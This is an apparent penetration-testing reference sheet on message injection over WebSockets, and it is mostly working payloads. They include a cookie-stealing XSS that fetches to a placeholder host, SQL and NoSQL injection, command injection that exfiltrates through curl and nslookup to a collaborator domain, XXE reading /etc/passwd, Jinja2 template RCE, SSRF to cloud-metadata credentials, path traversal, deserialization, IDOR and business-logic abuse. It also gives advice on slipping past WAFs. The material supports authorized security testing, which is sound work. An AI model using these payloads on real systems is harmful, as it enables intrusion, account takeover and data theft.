# Message Injection (both directions)

Once a socket is open, **every field of every frame is untrusted input**. Client→server
frames reach server sinks (SQL, shell, template, parser, deserializer, authz). Server→client
frames reach client DOM sinks and get **broadcast to other users**. WS traffic is frequently
a **WAF blind spot**, so payloads blocked on the HTTP path often work here verbatim — always
re-test. Use Burp WS Repeater or a non-browser client (`08`) to tamper individual frames.

This file is the depth behind catalog §C. Pick the injection by the message context: JSON
string, numeric id, XML/SOAP body, binary blob, or a URL/filename field.

---

## 0. Finding the sink

1. Capture a normal message in Burp WS history. Note the **grammar** (JSON? XML? STOMP?
   protobuf/binary? Socket.IO event?) and each field's apparent role (free text, id, url,
   filename, role/flag, price).
2. **Reflection test per field**: send a unique canary (`zqxj9123`) in one field at a time;
   watch (a) the reply frame, (b) *other users'* views (broadcast), (c) later renders
   (stored), (d) your OOB collaborator (blind). WS is async — the hit may arrive on another
   frame or to another session.
3. **Context** decides the payload. A value safe in a JSON string can be lethal once the
   client drops it into `innerHTML`, or the server concatenates it into SQL, or passes it to
   a shell.

---

## 1. XSS: WS data → client DOM sink ★

The classic PortSwigger pattern: a message the client renders. `{"message":"Hello"}` becomes
`<td>Hello</td>` in the DOM — so inject markup.

**Reflected (your own socket renders it):**
```json
{"message":"<img src=1 onerror=alert(document.domain)>"}
```
`⚑` `innerHTML`/`insertAdjacentHTML` do **not** execute `<script>` — use `<img onerror>`,
`<svg onload>`, `<details open ontoggle>`. `document.write` *will* run `<script>`.

**Stored / broadcast XSS (fires in other users' origin — high impact):**
```json
{"message":"<img src=x onerror=\"fetch('//‹YOUR-HOST›/c?'+encodeURIComponent(document.cookie))\">"}
```
Plant it, then view as a second user (or admin) to confirm it fires cross-user.

**Common client sinks for WS data:** `el.innerHTML = msg`, `$(x).html(msg)`,
`document.write(msg)`, `el.insertAdjacentHTML(...)`, `eval`/`Function` on message JSON,
`location = msg.url`, `new Function(msg.code)`. If the client runs `JSON.parse` then drops a
field into a sink, inject into *that* field. (Full XSS vector menu: `../xss`.)

**Scriptless / CSP-era variants** (markup only): dangling-markup `src='//‹YOUR-HOST›/?`,
`<base href>`, form-action hijack — see `../xss` §F.

---

## 2. SQL injection via message content

A message field concatenated into a server query. Same payloads as HTTP SQLi; delivered in a
frame. (Full catalog + DBMS matrix: `../sqli`.)

```json
{"user":"' OR '1'='1' -- "}                      // auth/filter bypass
{"id":"1 UNION SELECT username,password FROM users-- -"}   // in-band dump
{"user":"admin' AND SLEEP(5)-- -"}               // blind: measure reply latency
{"q":"'; SELECT pg_sleep(5)--"}                  // stacked (if driver batches)
{"user":"'; EXEC master..xp_dirtree '\\\\‹ID›.oast.site\\x'-- -"}  // OOB (MSSQL/Windows)
```
`⚑` No request/response pairing — for time-based, send one frame, time the *next* server
frame; automate with `websocket-turbo-intruder` or `ws-harness` + sqlmap (`08`).

---

## 3. NoSQL injection via JSON message ★

JSON frames map directly onto Mongo-style operators — no quote-breakout needed, which makes
WS JSON an especially clean NoSQLi surface. (Full catalog: `../nosqli`.)

```json
{"user":{"$ne":null},"pass":{"$ne":null}}        // auth bypass
{"user":"admin","pass":{"$regex":"^a"}}          // blind char-walk on the password
{"user":{"$gt":""},"pass":{"$gt":""}}            // return first user
{"$where":"sleep(5000)||true"}                   // JS eval time-based
{"user":{"$regex":"admin","$options":"i"}}       // enumerate accounts
```
`⚑` If the client sends the field as a *string*, you may need the server to parse a nested
object — confirm the server treats the field as a document, not a scalar.

---

## 4. Command injection via message content

A field reaching a shell (ping/trace tools, media/doc converters, git ops, backup names).
(Full catalog + separators/shells: `../command-injection`.)

```json
{"host":"127.0.0.1; id"}        {"host":"127.0.0.1 | id"}       {"host":"127.0.0.1 && id"}
{"file":"x$(id)"}               {"file":"a`id`"}                {"name":"$(curl ‹ID›.oast.site)"}
```
**Blind/OOB** (no echoed output):
```json
{"host":"127.0.0.1; curl http://‹ID›.oast.site/`whoami`"}
{"host":"127.0.0.1 & nslookup `whoami`.‹ID›.oast.site"}
```

---

## 5. XXE via an XML/SOAP message

When the message grammar is XML and the server parses with external entities enabled. (Full
catalog: `../xxe`.)
```xml
<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><msg>&x;</msg>
```
**OOB / blind** (parameter entity to your collaborator):
```xml
<?xml version="1.0"?><!DOCTYPE r [<!ENTITY % e SYSTEM "http://‹ID›.oast.site/x"> %e;]>
```
PortSwigger explicitly lists XXE as a message-injection class for WebSockets.

---

## 6. SSTI via a message field

A value rendered server-side through a template engine (notification templates, email
previews, chat macros, report names). (Full catalog + engine fingerprinting: `../ssti`.)
```json
{"name":"{{7*7}}"}   {"name":"${7*7}"}   {"name":"#{7*7}"}   {"name":"<%= 7*7 %>"}
{"name":"{{self.__init__.__globals__.__builtins__.__import__('os').popen('id').read()}}"}  // Jinja2 RCE
```
Look for `49` / `${49}` echoed back on the reply frame or in a downstream render.

---

## 7. SSRF via a URL field in a message

The message carries a URL the server fetches (avatar import, link preview, webhook test,
file import, image proxy). (Full catalog: the `ssrf` skill.)
```json
{"avatarUrl":"http://169.254.169.254/latest/meta-data/iam/security-credentials/"}
{"webhook":"http://127.0.0.1:6379/"}       {"url":"http://‹ID›.oast.site/"}       // confirm egress
{"url":"gopher://127.0.0.1:6379/_SET%20x%20y"}                                    // protocol smuggling
```

---

## 8. Path traversal / LFI via a message filename

The message names a file the server reads/serves/attaches.
```json
{"file":"../../../../etc/passwd"}       {"file":"..%2f..%2f..%2fetc%2fpasswd"}
{"download":"....//....//etc/passwd"}   {"path":"/var/www/../../etc/shadow"}
```

---

## 9. Insecure deserialization in a message ★

Binary frames (opcode `0x2`) or encoded text frames are frequently deserialized without
type-safety: Java `Serializable`, .NET `BinaryFormatter`, PHP `unserialize`, Python
`pickle`, Ruby Marshal, Node `node-serialize`, or schema formats (protobuf/MessagePack/
Avro) with unsafe type handling. (Full gadget-chain detail: `../deserialization` if present.)

- **Detect**: is the payload base64/hex of a known magic? Java `rO0AB…` / `AC ED 00 05`,
  PHP `O:` / `a:`, Python pickle `\x80`, .NET `AAEAAAD…`. Does flipping a byte change
  behavior/throw a deserialization error?
- **Exploit**: send a gadget-chain blob on the binary channel (e.g. ysoserial for Java). On
  prod, **probe** (type confusion, error oracle) rather than detonate RCE.
- **Type confusion**: send a type the handler doesn't expect on the binary opcode to trigger
  mass-assignment / object injection.

---

## 10. IDOR via a message object id ★

Auth is pinned at the handshake but the message carries the object it operates on — swap the
id for another user's/tenant's. (Full catalog: `../idor`.)
```json
{"action":"getMessages","conversationId":"‹OTHER-USER-CONVO›"}
{"action":"readNotification","userId":"‹VICTIM-ID›"}
{"type":"subscribe","channel":"orders:‹OTHER-TENANT›"}
```
If the socket returns the other user's data, it's IDOR + missing per-message authz (`05`).

---

## 11. Authorization & business-logic over WS

The server trusts client-supplied authority/value fields in the message:
```json
{"action":"setRole","user":"me","role":"admin"}         // client-set role
{"action":"purchase","itemId":42,"price":0}             // client-set price
{"action":"transfer","from":"‹VICTIM›","to":"‹ME›","amount":1}   // client-set source account
{"action":"deleteUser","id":7}                          // privileged action as low-priv user
```
Also test **sequence/logic**: skip a required step (pay before ship), replay a privileged
message (no nonce, §`03`/G6), or send messages out of the intended state order. (Full
patterns: `../business-logic`.)

---

## 12. Where this chains

- Reflected/broadcast XSS → session/action theft, cross-user compromise (`06`, `../xss`).
- SQLi/NoSQLi → data dump or auth bypass → ATO (`06`).
- Command injection / deserialization / SSTI → **RCE** (`06`).
- IDOR + no per-message authz → read/modify any user/tenant (`05`, `06`).
- SSRF → cloud metadata / internal services (`06`).
